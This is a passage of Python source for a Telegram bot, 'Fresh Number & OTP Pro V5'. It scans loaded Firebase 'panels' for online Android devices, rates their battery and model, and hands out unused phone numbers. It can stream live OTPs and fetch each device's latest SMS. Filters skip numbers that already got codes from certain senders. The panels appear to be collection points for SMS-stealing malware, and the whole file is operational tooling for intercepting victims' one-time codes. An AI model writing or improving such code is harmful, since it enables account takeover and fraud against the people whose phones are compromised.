            if item.get("phone") not in USED_NUMBERS:
                candidate = item
                break
        if candidate is None:
            while RANKED_DEVICES:
                item = RANKED_DEVICES.pop(0)
                if item.get("phone") not in USED_NUMBERS:
                    candidate = item
                    break

    if candidate is None and ENGINE_INSTANCE and ENGINE_LOOP:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
        with DATA_LOCK:
            while PREWARMED_QUEUE:
                item = PREWARMED_QUEUE.pop(0)
                if item.get("phone") not in USED_NUMBERS:
                    candidate = item
                    break

    if not candidate:
        safe_send_message(
            chat_id,
            f"⚠️ <b>No matching online numbers available right now.</b>\n"
            f"🟢 Raw Online: <code>{STATS['total_online_raw']}</code> | 🧹 Filtered Out: <code>{STATS['filtered_out']}</code>\n"
            f"🎯 Filters: <i>{get_active_filters_summary()}</i>",
            parse_mode="HTML",
            reply_markup=get_reply_keyboard()
        )
        return

    phone = candidate["phone"]
    cid = candidate["cid"]
    panel = candidate["panel"]
    last_ts = candidate.get("last_msg_ts", 0.0)
    sms_count = candidate.get("sms_count", 0)
    vitality = candidate.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android"})
    rel_time, exact_time = format_msg_time(last_ts)

    STATS["dispensed"] += 1
    persist_used_number(phone)
    rebuild_filtered_pools_from_cache()

    claimed_entry = {
        "phone": phone,
        "cid": cid,
        "panel": panel,
        "panel_entry": candidate.get("panel_entry", panel),
        "sms_subpath": candidate.get("sms_subpath", "messages"),
        "claimed_at": time.time(),
        "vitality": vitality,
    }
    persist_claimed_entry(claimed_entry)
    tid = register_target(claimed_entry)

    text = (
        "📱 <b>FRESH ONLINE NUMBER ASSIGNED</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📞 <b>Phone:</b> <code>{html.escape(phone)}</code> <i>(Tap to Copy)</i>\n"
        f"💓 <b>Health:</b> <code>{html.escape(vitality['badge'])}</code> (🔋 {html.escape(str(vitality.get('battery', 'N/A')))})\n"
        f"📱 <b>Model:</b> <code>{html.escape(str(vitality.get('model', 'Android')))}</code>\n"
        f"🕒 <b>Last Valid SMS (IST):</b> <code>{exact_time} ({rel_time})</code>\n"
        f"📊 <b>Messages:</b> <code>{sms_count}</code> | 🟢 <b>Remaining Live:</b> <code>{STATS['total_live_numbers']}</code>\n"
        f"🎯 <b>Filters Passed:</b> <i>{get_active_filters_summary()}</i>\n"
        f"🌐 <b>Panel:</b> <code>{html.escape(panel)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("⚡ Stream Live OTP", f"stream:{tid}", "success"),
        ib("📩 Fetch Latest 5 Msg", f"fetch:{tid}", "primary")
    )
    kb.add(
        ib("💓 Re-Check Health", f"check:{tid}", "primary"),
        ib("🔄 Next Fresh Number", "extract_fresh", "success")
    )
    safe_send_message(chat_id, text, parse_mode="HTML", reply_markup=kb)


# ─── ADMIN GATE & HANDLERS ───────────────────────────────────────────────────
def check_admin_access(message_or_call) -> bool:
    uid = message_or_call.from_user.id
    if uid != ADMIN_USER_ID:
        chat_id = message_or_call.chat.id if hasattr(message_or_call, "chat") else message_or_call.message.chat.id
        if hasattr(message_or_call, "id") and hasattr(message_or_call, "data"):
            try:
                bot.answer_callback_query(message_or_call.id, "⛔ Admin only.", show_alert=True)
            except Exception:
                pass
        safe_send_message(chat_id, f"⛔ <b>Access Denied!</b> Admin (<code>{ADMIN_USER_ID}</code>) only.", parse_mode="HTML")
        return False
    return True


@bot.message_handler(commands=["start", "menu", "help"])
def start_command(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    STORE["last_chat_id"] = chat_id
    save_store()
    pop_state(message.from_user.id)
    # Single clean dashboard message (no double message spam)
    send_dashboard(chat_id, attach_reply_kb=True)


@bot.message_handler(commands=["extract", "rank", "rescan", "stop", "bigbon", "claimed", "filters", "panels"])
def quick_commands(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    cmd = (message.text or "").split()[0].lower()
    if cmd == "/extract":
        dispense_fresh_number(chat_id)
    elif cmd == "/claimed":
        send_claimed_menu(chat_id)
    elif cmd == "/filters":
        send_filter_menu_message(chat_id)
    elif cmd == "/panels":
        send_panels_list_message(chat_id)
    elif cmd == "/bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        rebuild_filtered_pools_from_cache()
        send_filter_menu_message(chat_id)
    elif cmd == "/rescan":
        if ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices(notify_chat=chat_id))
    elif cmd == "/stop":
        stopped = 0
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
                stopped += 1
        ACTIVE_STREAMS.clear()
        safe_send_message(chat_id, f"⏹ <b>Stopped {stopped} stream(s).</b>", parse_mode="HTML", reply_markup=get_reply_keyboard())
    elif cmd == "/rank":
        _send_live_rank_report(chat_id)


@bot.message_handler(content_types=["document"])
def handle_document_upload(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    user_id = message.from_user.id
    doc = message.document
    file_name = doc.file_name or "panels.txt"
    try:
        file_info = bot.get_file(doc.file_id)
        raw_bytes = bot.download_file(file_info.file_path)
        try:
            content = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            content = raw_bytes.decode("latin-1", errors="ignore")

        added, dupes, total = _add_panels_from_text(content)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())

        if total == 0:
            safe_send_message(chat_id, f"❌ No valid Firebase URLs found in <code>{html.escape(file_name)}</code>.", parse_mode="HTML")
        else:
            safe_send_message(
                chat_id,
                f"🎉 <b>Panels Loaded ({html.escape(file_name)}):</b> Found <code>{total}</code> | Added <code>{added}</code> | Dupes <code>{dupes}</code> | Total <code>{len(STORE['panels'])}</code>\n"
                "⚡ <i>Background online scan started.</i>",
                parse_mode="HTML",
                reply_markup=get_reply_keyboard()
            )
    except Exception as e:
        safe_send_message(chat_id, f"❌ File read error: <code>{html.escape(str(e))}</code>", parse_mode="HTML")


@bot.message_handler(func=lambda m: True)
def handle_text(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    user_id = message.from_user.id
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    raw_text = (message.text or "").strip()
    low = raw_text.lower()

    # ReplyKeyboard direct navigation (spam-free)
    if low in ("🏠 main menu", "main menu", "menu", "back", "wapas", "cancel", "home", "🏠 dashboard"):
        pop_state(user_id)
        send_dashboard(chat_id, attach_reply_kb=True)
        return

    if raw_text.startswith("⚡ Extract Fresh Number") or raw_text.startswith("⚡ Extract Number"):
        pop_state(user_id)
        dispense_fresh_number(chat_id)
        return

    if raw_text == "📊 Live Rank Top 10":
        pop_state(user_id)
        _send_live_rank_report(chat_id)
        return

    if raw_text in ("📋 My Claimed Numbers", "📋 Claimed Pool"):
        pop_state(user_id)
        send_claimed_menu(chat_id)
        return

    if raw_text == "📡 Live Radar":
        pop_state(user_id)
        send_live_radar_message(chat_id)
        return

    if raw_text == "🎯 Filter Rules":
        pop_state(user_id)
        send_filter_menu_message(chat_id)
        return

    if raw_text == "🔄 Re-Scan Online":
        pop_state(user_id)
        if IS_SCANNING:
            safe_send_message(chat_id, "⏳ <b>Online scan already chal raha hai...</b>", parse_mode="HTML")
            return
        msg = safe_send_message(chat_id, "🔄 <b>Scanning all panels for strictly ONLINE numbers...</b>", parse_mode="HTML")
        if ENGINE_INSTANCE:
            def _notify_after():
                try:
                    _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=90)
                    safe_edit_or_send(
                        chat_id, msg.message_id if msg else None,
                        f"✅ <b>Online Scan Complete!</b>\n"
                        f"🟢 <b>Total Live Numbers:</b> <b>{STATS['total_live_numbers']}</b> (Raw Online: <code>{STATS['total_online_raw']}</code>)\n"
                        f"🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code> | 🔒 <b>Locked (423):</b> <code>{STATS['locked_panels']}</code>\n"
                        f"⏱ <b>Time:</b> <code>{LAST_SCAN_DURATION}s</code>",
                        reply_markup=get_main_menu_keyboard()
                    )
                except Exception as ex:
                    safe_edit_or_send(chat_id, msg.message_id if msg else None, f"❌ Scan error: <code>{html.escape(str(ex))}</code>")
            threading.Thread(target=_notify_after, daemon=True).start()
        return

    if raw_text == "📂 Panels":
        pop_state(user_id)
        send_panels_list_message(chat_id)
        return

    if raw_text in ("➕ Add Panels", "➕ Add Panel"):
        set_state(user_id, step="add_panel")
        safe_send_message(
            chat_id,
            "📝 <b>Add Firebase Panels:</b> URLs (<code>url|||key</code>, <code>?s=</code>) ya <b>.txt / .json file</b> bhejein.",
            parse_mode="HTML"
        )
        return

    if raw_text == "⚙️ Settings":
        pop_state(user_id)
        send_settings_menu(chat_id)
        return

    if raw_text == "⏹ Stop Streams":
        pop_state(user_id)
        stopped = 0
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
                stopped += 1
        ACTIVE_STREAMS.clear()
        safe_send_message(chat_id, f"⏹ <b>Stopped {stopped} active stream(s).</b>", parse_mode="HTML", reply_markup=get_reply_keyboard())
        return

    # State machine for Custom Sender+Msg Filter Wizard
    st = get_state(user_id)
    step = st.get("step")

    if step == "filter_sender":
        if "|" in raw_text:
            s_part, m_part = raw_text.split("|", 1)
            sender_val = "*" if s_part.strip().lower() in ("", "*", "any", "all") else s_part.strip()
            msg_val = "*" if m_part.strip().lower() in ("", "*", "any", "all") else m_part.strip()
            set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
            _ask_filter_mode(chat_id, sender_val, msg_val)
            return

        sender_val = "*" if low in ("*", "any", "all") else raw_text
        set_state(user_id, step="filter_msg", sender=sender_val)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            f"✅ <b>Sender:</b> <code>{html.escape(sender_val)}</code>\n\n"
            "💬 <b>Step 2/3 — Message Keyword / Pattern likhein:</b>\n"
            "<i>Example: <code>OTP</code> ya <code>Reward Code, verify</code> ya <code>re:\\b\\d{7}\\b</code></i>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if step == "filter_msg":
        msg_val = "*" if low in ("*", "any", "all") else raw_text
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
        _ask_filter_mode(chat_id, sender_val, msg_val)
        return

    # Direct Firebase URL paste
    if "firebaseio.com" in low or "firebasedatabase.app" in low or "?s=" in low:
        added, dupes, total = _add_panels_from_text(raw_text)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())
        safe_send_message(
            chat_id,
            f"✅ <b>Panels Added:</b> <code>{added}</code> (Dupes: {dupes} | Total: <code>{len(STORE['panels'])}</code>)",
            parse_mode="HTML",
            reply_markup=get_reply_keyboard()
        )
        return

    # Direct 10-digit phone lookup
    ph = clean_phone(raw_text)
    if ph and len(re.sub(r"\D", "", raw_text)) <= 13:
        target = None
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                target = _run_async(ENGINE_INSTANCE.lookup_phone_across_cache(ph), timeout=10)
            except Exception:
                pass
        if target:
            tid = register_target(target)
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
            kb.add(ib("💓 Live Health", f"check:{tid}", "primary"))
            safe_send_message(
                chat_id,
                f"📱 <b>NUMBER FOUND:</b> <code>{ph}</code>\n"
                f"💓 <b>Health:</b> <code>{html.escape(target.get('vitality', {}).get('badge', 'Online'))}</code>\n"
                f"🌐 <b>Panel:</b> <code>{html.escape(target['panel'])}</code>",
                parse_mode="HTML",
                reply_markup=kb
            )
        else:
            safe_send_message(
                chat_id,
                f"❌ Number <code>{ph}</code> online cache mein nahi mila. <b>🔄 Re-Scan Online</b> dabakar refresh karein.",
                parse_mode="HTML"
            )
        return

    send_dashboard(chat_id, attach_reply_kb=True)


def _ask_filter_mode(chat_id: int, sender_val: str, msg_val: str):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(ib("🚫 EXCLUDE Numbers Matching This (Virgin/Fresh Mode)", "save_rule:exclude", "danger"))
    kb.add(ib("✅ ONLY MATCH Numbers Having This SMS", "save_rule:only", "success"))
    kb.add(ib("❌ Cancel", "filter_menu", "primary"))
    safe_send_message(
        chat_id,
        "🎯 <b>Step 3/3 — Action Select Karein:</b>\n"
        f"🏢 Sender: <code>{html.escape(sender_val)}</code> | 💬 Msg: <code>{html.escape(msg_val)}</code>",
        parse_mode="HTML",
        reply_markup=kb
    )


@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    if not check_admin_access(call):
        return
    global CURRENT_CHAT_ID
    user_id = call.from_user.id
    chat_id = call.message.chat.id
    msg_id = call.message.message_id
    data = call.data or ""
    CURRENT_CHAT_ID = chat_id

    if data == "noop":
        bot.answer_callback_query(call.id)
        return

    if data == "main_menu":
        bot.answer_callback_query(call.id, "🔄 Updated")
        pop_state(user_id)
        send_dashboard(chat_id, msg_id)
        return

    if data == "extract_fresh":
        bot.answer_callback_query(call.id, "⚡ Extracting...")
        dispense_fresh_number(chat_id)
        return

    if data == "live_radar":
        bot.answer_callback_query(call.id, "🔄 Refreshed")
        send_live_radar_message(chat_id, msg_id)
        return

    if data == "live_rank":
        bot.answer_callback_query(call.id, "🔄 Ranked")
        _send_live_rank_report(chat_id, msg_id)
        return

    if data == "rescan_now":
        if IS_SCANNING:
            bot.answer_callback_query(call.id, "⏳ Scan already running!")
            return
        bot.answer_callback_query(call.id, "🔄 Scanning online devices...")
        if ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices(notify_chat=chat_id))
        return

    # ── Filters ──
    if data == "filter_menu":
        bot.answer_callback_query(call.id)
        pop_state(user_id)
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "toggle_bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"Bigbon: {'ON' if STORE['bigbon_filter'] else 'OFF'} ({STATS['total_live_numbers']} Live)")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "add_filter_wizard":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="filter_sender")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Sender (*)", "filter_any_sender", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            "🏢 <b>Step 1/3 — Sender likhein</b> (e.g. <code>BGCITY, BIGBKT</code>)\n"
            "<i>Ya 1-line shortcut bhejein: <code>SENDER | MESSAGE</code></i>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "filter_any_sender":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="filter_msg", sender="*")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(chat_id, "💬 <b>Step 2/3 — Message Keyword likhein:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data == "filter_any_msg":
        bot.answer_callback_query(call.id)
        st = get_state(user_id)
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg="*")
        _ask_filter_mode(chat_id, sender_val, "*")
        return

    if data.startswith("save_rule:"):
        mode = data.split(":", 1)[1]
        st = pop_state(user_id) or {}
        sender_val = st.get("sender", "*")
        msg_val = st.get("msg", "*")
        if sender_val == "*" and msg_val == "*":
            bot.answer_callback_query(call.id, "⚠️ Both cannot be *!")
            return
        name = f"{sender_val if sender_val != '*' else 'ANY'} → {msg_val if msg_val != '*' else 'ANY'}"[:28]
        new_rule = {
            "id": f"r{int(time.time() * 1000) % 1000000}",
            "name": name,
            "sender": sender_val,
            "msg": msg_val,
            "mode": mode,
            "is_regex": False,
            "enabled": True,
        }
        with DATA_LOCK:
            STORE.setdefault("custom_filters", []).append(new_rule)
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"✅ Rule Saved! {STATS['total_live_numbers']} Live pass")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("toggle_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            for r in STORE.get("custom_filters", []):
                if r.get("id") == rid:
                    r["enabled"] = not r.get("enabled", True)
                    break
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"🔄 Toggled! {STATS['total_live_numbers']} Live pass")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("del_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            STORE["custom_filters"] = [r for r in STORE.get("custom_filters", []) if r.get("id") != rid]
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, "🗑 Deleted!")
        send_filter_menu_message(chat_id, msg_id)
        return

    # ── Claimed & Streams ──
    if data == "menu_claimed":
        bot.answer_callback_query(call.id)
        send_claimed_menu(chat_id, msg_id)
        return

    if data == "refresh_claimed":
        bot.answer_callback_query(call.id, "💓 Checking vitality...")
        if ENGINE_INSTANCE and ENGINE_LOOP:
            async def _refresh():
                with DATA_LOCK:
                    items = list(CLAIMED_POOL[:12])
                await asyncio.gather(
                    *[ENGINE_INSTANCE.check_device_vitality(c.get("panel_entry") or c["panel"], c["cid"], c.get("sms_subpath")) for c in items],
                    return_exceptions=True
                )
            try:
                res = _run_async(_refresh(), timeout=20)
            except Exception:
                pass
        send_claimed_menu(chat_id, msg_id)
        return

    if data == "clear_claimed_confirm":
        with DATA_LOCK:
            CLAIMED_POOL.clear()
        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("TRUNCATE TABLE fresh_claimed_pool;")
                conn.commit()
            except Exception:
                pass
            finally:
                conn.close()
        save_store()
        bot.answer_callback_query(call.id, "🗑 Claimed cleared!")
        send_claimed_menu(chat_id, msg_id)
        return

    if data.startswith("manage:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        bot.answer_callback_query(call.id)
        v = target.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android"})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
        kb.add(ib("💓 Re-Check", f"check:{tid}", "primary"), ib("📋 Claimed", "menu_claimed", "primary"))
        safe_edit_or_send(
            chat_id, msg_id,
            f"📱 <b>{html.escape(target['phone'])}</b>\n"
            f"💓 {html.escape(v['badge'])} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"📱 {html.escape(str(v.get('model', 'Android')))} | 🌐 <code>{html.escape(target['panel'])}</code>",
            reply_markup=kb
        )
        return

    if data.startswith("check:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Expired")
            return
        v = target.get("vitality", {"badge": "N/A", "battery": "N/A", "model": "Android", "last_ts": 0.0})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        bot.answer_callback_query(call.id, f"{v['badge']} | 🔋 {v.get('battery', 'N/A')}", show_alert=True)
        return

    if data.startswith("stream:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target or not ENGINE_INSTANCE or not ENGINE_LOOP:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        if not STORE.get("multi_stream", True) and ACTIVE_STREAMS:
            for sinfo in list(ACTIVE_STREAMS.values()):
                t = sinfo.get("task")
                if t and not t.done():
                    ENGINE_LOOP.call_soon_threadsafe(t.cancel)
            ACTIVE_STREAMS.clear()
        if tid in ACTIVE_STREAMS:
            bot.answer_callback_query(call.id, "⚡ Stream already active!")
            return

        fut = asyncio.run_coroutine_threadsafe(ENGINE_INSTANCE.stream_device_otps(target, tid, chat_id), ENGINE_LOOP)
        ACTIVE_STREAMS[tid] = {"task": fut, "target": target, "started_at": time.time(), "hits": 0}
        bot.answer_callback_query(call.id, f"🚀 Streaming {target['phone']}!")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"), ib("⏹ Stop Stream", f"stop_one:{tid}", "danger"))
        safe_send_message(
            chat_id,
            f"🚀 <b>Listening Live:</b> <code>{html.escape(target['phone'])}</code>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("stop_one:"):
        tid = data.split(":", 1)[1]
        sinfo = ACTIVE_STREAMS.pop(tid, None)
        if sinfo and sinfo.get("task") and ENGINE_LOOP:
            ENGINE_LOOP.call_soon_threadsafe(sinfo["task"].cancel)
        bot.answer_callback_query(call.id, "⏹ Stream stopped!")
        return

    if data.startswith("fetch:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target or not ENGINE_INSTANCE or not ENGINE_LOOP:
            bot.answer_callback_query(call.id, "⚠️ Expired")
            return
        bot.answer_callback_query(call.id, "📩 Fetching...")
        try:
            report = _run_async(
                ENGINE_INSTANCE.fetch_latest_5_messages(
                    target.get("panel_entry") or target["panel"],
                    target["cid"],
                    target["phone"],
                    target.get("sms_subpath")
                ),
                timeout=15
            )
        except Exception as e:
            report = f"❌ Error: <code>{html.escape(str(e))}</code>"
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("🔄 Next Fresh", "extract_fresh", "primary"))
        safe_send_message(chat_id, report, parse_mode="HTML", reply_markup=kb)
        return

    # ── Panels & Settings ──
    if data == "add_panel":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="add_panel")
        safe_send_message(chat_id, "📝 <b>Send Firebase URLs or .txt/.json file:</b>", parse_mode="HTML")
        return

    if data == "view_panels":
        bot.answer_callback_query(call.id)
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "prune_locked_panels":
        with DATA_LOCK:
            before = len(STORE["panels"])
            STORE["panels"] = [p for p in STORE["panels"] if _parse_panel_entry(p)[0] not in LOCKED_PANELS]
            removed = before - len(STORE["panels"])
            LOCKED_PANELS.clear()
            STATS["locked_panels"] = 0
        save_store()
        _sync_panels_txt_file()
        bot.answer_callback_query(call.id, f"🧹 Removed {removed} locked panels!")
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "clear_panels_prompt":
        bot.answer_callback_query(call.id)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚠️ Yes, Clear All", "clear_panels_action", "danger"), ib("❌ Cancel", "view_panels", "primary"))
        safe_edit_or_send(chat_id, msg_id, "⚠️ <b>Delete ALL panels?</b>", reply_markup=kb)
        return

    if data == "clear_panels_action":
        with DATA_LOCK:
            STORE["panels"] = []
            ALL_ONLINE_CACHE.clear()
            RANKED_DEVICES.clear()
            PREWARMED_QUEUE.clear()
            STATS["total_online_raw"] = 0
            STATS["total_live_numbers"] = 0
        save_store()
        _sync_panels_txt_file()
        bot.answer_callback_query(call.id, "🗑 Panels cleared!")
        send_dashboard(chat_id, msg_id)
        return

    if data == "clear_used":
        clear_used_numbers_db()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"🗑 Used cleared! {STATS['total_live_numbers']} Live ready")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "settings_menu":
        bot.answer_callback_query(call.id)
        send_settings_menu(chat_id, msg_id)
        return

    if data == "cycle_prewarm_target":
        choices = [10, 20, 35, 50]
        cur = STORE.get("prewarm_target", 20)
        STORE["prewarm_target"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 20
        save_store()
        rebuild_filtered_pools_from_cache()
        bot.answer_callback_query(call.id, f"⚡ Buffer: {STORE['prewarm_target']}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "cycle_concurrency":
        choices = [150, 250, 400, 600]
        cur = STORE.get("concurrency", 250)
        STORE["concurrency"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 250
        save_store()
        bot.answer_callback_query(call.id, f"🚀 Concurrency: {STORE['concurrency']}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "toggle_multi_stream":
        STORE["multi_stream"] = not STORE.get("multi_stream", True)
        save_store()
        bot.answer_callback_query(call.id, f"🔀 Multi-Stream: {'ON' if STORE['multi_stream'] else 'OFF'}")
        send_settings_menu(chat_id, msg_id)
        return

    if data == "toggle_auto_prewarm":
        STORE["auto_prewarm"] = not STORE.get("auto_prewarm", True)
        save_store()
        bot.answer_callback_query(call.id, f"🔁 Auto Scan: {'ON' if STORE['auto_prewarm'] else 'OFF'}")
        send_settings_menu(chat_id, msg_id)
        return

    bot.answer_callback_query(call.id)


# ─── RENDER HEALTH WEB SERVER ────────────────────────────────────────────────
def start_web_server():
    import http.server
    import socketserver
    port = int(os.environ.get("PORT", 8080))

    class Handler(http.server.SimpleHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Fresh Number & OTP Pro V5 is alive!")

        def log_message(self, format, *args):
            return

    class ReusableTCPServer(socketserver.TCPServer):
        allow_reuse_address = True

    try:
        with ReusableTCPServer(("", port), Handler) as httpd:
            logger.info(f"Health server running on port {port}")
            httpd.serve_forever()
    except Exception as e:
        logger.warning(f"Health server notice on port {port}: {e}")


# ─── MAIN ENTRY ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    init_db()
    load_store()
    start_engine_loop()
    threading.Thread(target=start_web_server, daemon=True).start()

    print("🤖 Fresh Number & OTP Pro V5 start ho raha hai...")
    print(f"   Admin ID: {ADMIN_USER_ID} | Panels: {len(STORE['panels'])} | Filters: {len(STORE['custom_filters'])}")

    try:
        bot.delete_webhook(drop_pending_updates=True)
    except Exception:
        try:
            bot.remove_webhook()
        except Exception:
            pass

    target_chat = CURRENT_CHAT_ID or STORE.get("last_chat_id") or ADMIN_USER_ID
    try:
        send_dashboard(target_chat, attach_reply_kb=True)
    except Exception:
        pass

    while True:
        try:
            bot.infinity_polling(timeout=15, long_polling_timeout=10, skip_pending=True)
            break
        except ApiTelegramException as e:
            if getattr(e, "error_code", None) == 409:
                print("⚠️ Telegram 409 Conflict: waiting 15s...")
                time.sleep(15)
                continue
            elif getattr(e, "error_code", None) == 429:
                retry_after = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 10)
                time.sleep(min(retry_after, 30))
            else:
                logger.error(f"Polling ApiTelegramException: {e}")
                time.sleep(3)
        except KeyboardInterrupt:
            save_store()
            print("\n👋 Bot stopped.")
            break
        except Exception as e:
            logger.error(f"Polling error: {e}")
            time.sleep(3)
